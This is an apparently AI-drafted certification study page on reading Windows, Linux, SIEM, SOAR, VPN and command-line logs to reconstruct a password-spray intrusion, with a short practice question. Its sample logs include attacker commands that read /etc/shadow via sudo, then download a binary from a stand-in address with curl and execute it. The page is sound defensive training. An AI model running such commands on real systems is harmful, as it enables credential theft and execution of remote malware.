---
id: cbr-l-3.5
exam: cbrops
exam_version: "v1.2 (200-201 CCNACBR)"
objective_ids: [cbr-3.5]
lang: en
title: "Reading OS, SIEM, SOAR, application and command line logs"
summary: "How to interpret Windows event logs, Linux syslog and auth logs, SIEM alerts, SOAR playbook records, application logs and command line history to identify what happened in an event, with the key fields and event IDs analysts use."
origin: ai-draft
sources:
  - url: https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4625
    title: "Event 4625, An account failed to log on (Microsoft Learn)"
    checked: 2026-11-25
    expect: ["an account failed to log on"]
  - url: https://csrc.nist.gov/pubs/sp/800/92/r1/ipd
    title: "NIST SP 800-92 Rev. 1 (initial public draft), Cybersecurity Log Management Planning Guide"
    checked: 2026-11-25
    expect: ["log management"]
  - url: https://csrc.nist.gov/glossary/term/security_orchestration_automation_and_response
    title: "Security orchestration, automation and response (NIST CSRC glossary)"
    checked: 2026-11-25
    expect: ["orchestration"]
review:
  expert: { by: "", date: "" }
  second: { by: "", date: "" }
status: draft
---

:::brief Scenario
At 03:20 the SIEM raises a medium alert: "Possible password spraying followed by successful logon." A SOAR playbook has already enriched it and paused for an analyst decision. The night-shift analyst has five kinds of logs in front of her: Windows Security events from a domain controller, Linux authentication logs from a jump server, the SIEM alert, the SOAR case record, the VPN application log and the bash history of an account on the jump server. She must read them together and state what happened.
:::

## What you need to know

### Windows event logs

Windows records events in logs such as **Security**, **System**, **Application**, and specialized logs like PowerShell Operational. Each event has an **event ID**, time, computer, source and fields. Important Security event IDs:

| Event ID | Meaning |
|---|---|
| 4624 | An account was successfully logged on (with logon type) |
| 4625 | An account failed to log on (with failure reason and status code) |
| 4634 / 4647 | Logoff |
| 4648 | Logon with explicit credentials |
| 4672 | Special privileges assigned to new logon (admin-level logon) |
| 4688 | A new process was created (with command line if enabled) |
| 4720 | A user account was created |
| 4728 / 4732 | Member added to a security-enabled global / local group |
| 4740 | A user account was locked out |
| 1102 | The audit log was cleared |

Other useful IDs: System 7045 (new service installed), PowerShell 4104 (script block logging). **Logon types** in 4624 and 4625: 2 interactive, 3 network, 4 batch, 5 service, 7 return to a locked workstation, 10 remote interactive (RDP). Event 4625 includes a status code; for example 0xC000006A means a wrong password for an existing account and 0xC0000064 means the user name does not exist.

### Linux logs

Linux uses **syslog** (rsyslog) files in `/var/log` and the **systemd journal**. Key files: `/var/log/auth.log` (Debian, Ubuntu) or `/var/log/secure` (Red Hat family) for authentication, sudo and SSH; `/var/log/syslog` or `/var/log/messages` for general system messages. A syslog line has a timestamp, host, process name and PID, and message:

```text
Nov 25 03:14:52 jump01 sshd[2231]: Accepted password for opsadmin from 198.51.100.40 port 51522 ssh2
Nov 25 03:15:30 jump01 sudo:  opsadmin : TTY=pts/0 ; PWD=/home/opsadmin ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow
```

### Application logs

Applications write their own logs: web servers (requests, status codes), VPNs (sessions, users, source addresses), databases (queries, logons). Formats vary, so the SIEM normalizes them. Key fields to look for: time, user, source address, action, result.

### Command line logs

Command history (`~/.bash_history` on Linux), Windows process creation events with command lines (4688 or EDR), and PowerShell logs show exactly what someone typed or ran. They reveal attacker intent: discovery commands, downloads, credential access, persistence. History files can be edited or disabled by attackers, so central logging is more reliable.

### SIEM alerts

A **SIEM alert** is the result of a correlation rule or analytic across normalized events. It usually contains the rule name, severity, time window, the entities involved (users, hosts, IPs) and the contributing events. The alert is a summary; analysts open the underlying events to confirm.

### SOAR records

A **SOAR** case shows the playbook that ran, the enrichment results (IP reputation, geolocation, user details), actions taken automatically, and steps waiting for an analyst. Reading it tells you what has already been done, so you neither repeat nor miss steps.

### Normalization and parsing

Each source writes its own format: Windows events in XML, Linux syslog as text lines, applications in JSON or custom layouts. The SIEM parses these into common fields such as user, source IP, destination, action and result. When a parser fails, fields end up empty and correlation rules stop matching, which is a silent visibility gap. If an alert seems to be missing obvious data, check the raw event and the parser before concluding that the data does not exist.

## How it works in practice

The analyst reads the logs in time order.

```text
SIEM alert 03:20  Rule: "Password spray then success"  Severity: Medium
  Entities: src 198.51.100.40, 212 accounts, success for opsadmin

Domain controller, Security log
  03:02 to 03:13  4625 x 212 accounts, logon type 3, src 198.51.100.40
                  Status 0xC000006A (bad password) for 209, 0xC0000064 for 3 (no such user)
  03:14:10        4624 opsadmin, logon type 3, src 198.51.100.40 (via VPN)
  03:14:11        4672 opsadmin (special privileges: member of server admins)

VPN application log
  03:13:58 user=opsadmin src_public=198.51.100.40 assigned_ip=10.99.0.45 result=SUCCESS mfa=not_required (legacy group)

jump01 /var/log/auth.log
  03:14:52 sshd: Accepted password for opsadmin from 10.99.0.45
  03:15:30 sudo: opsadmin COMMAND=/usr/bin/cat /etc/shadow

jump01 ~opsadmin/.bash_history (copied by EDR)
  whoami; id; cat /etc/shadow; curl -o /tmp/s hxxp://203.0.113.80/s; chmod +x /tmp/s; /tmp/s

SOAR case 9182
  Enrichment: 198.51.100.40 = VPS provider, seen in 3 spray reports this week
  Auto actions: none (account is privileged; playbook requires analyst approval)
  Pending: [Disable opsadmin] [Kill VPN session] [Isolate jump01]
```

### What happened

An attacker sprayed one password across 212 accounts from a hosting provider address. One privileged account, opsadmin, used that password, and its VPN group did not require MFA. The attacker logged on through the VPN, then SSH to the jump server, read the shadow file with sudo, and downloaded and ran a binary. The analyst approves all three pending SOAR actions, opens an incident, and flags the legacy VPN group without MFA as the root cause.

### Reading tips

Put events from all sources on one timeline in UTC. Pivot on shared fields: the source IP links the spray to the VPN, the assigned VPN IP links the VPN to SSH, and the username links them all.

### Explain a late alert
A database reports an event at 11:04:20 UTC. The collector receives it at 11:08:50 and the analyst console displays an alert at 11:09:10. The event spent four minutes and thirty seconds reaching the collector and another twenty seconds reaching the display. Those intervals point to different owners.

Before assigning the delay, confirm that all clocks use a common reference and that the fields really represent occurrence, receipt and display. A dashboard configured for local time may shift the apparent sequence. Ask the collection owner whether a backlog affected neighbouring events from the same source. If only one record arrived late, compare its source sequence number with adjacent records. Retain the original timestamps alongside the normalized timeline so the next analyst can reproduce the calculation and distinguish an ingestion delay from time spent on human review.

:::predict At 23:41, the database audit log records a DELETE by mgr118, Windows logs show the account signed in at 23:37, and the SIEM alert arrived at 23:42. Which record should anchor the event time, and why?
Use the database audit log as the event-time source because it records the database action directly; use the Windows and SIEM records to corroborate identity context and alert timing.
:::

:::warning Common pitfalls
- **Stopping at the SIEM alert.** Confirm with the raw events behind it.
- **Ignoring status codes and logon types.** They distinguish wrong passwords from unknown users, and RDP from network logons.
- **Trusting local history files.** Attackers delete or disable them; prefer central command logging.
- **Mixed time zones.** Normalize to UTC before building a timeline.
- **Repeating SOAR steps.** Read what the playbook already did.
:::

:::exam-lens Exam focus
- Interpret Windows Security events such as 4624, 4625, 4672, 4688, 4720 and 1102.
- Read Linux auth and syslog lines for SSH and sudo activity.
- Use SIEM alerts and SOAR case records to understand an event and its status.
- Use command line logs to identify attacker actions.
:::

## Summary

- Windows event IDs and logon types tell who logged on, how, and with what privileges.
- Linux auth.log or secure records SSH and sudo activity; syslog and the journal hold the rest.
- Application and command line logs show what users and attackers actually did.
- SIEM alerts summarize correlated events; SOAR records show enrichment and actions.
- Build one timeline and pivot on IPs, users and hosts.
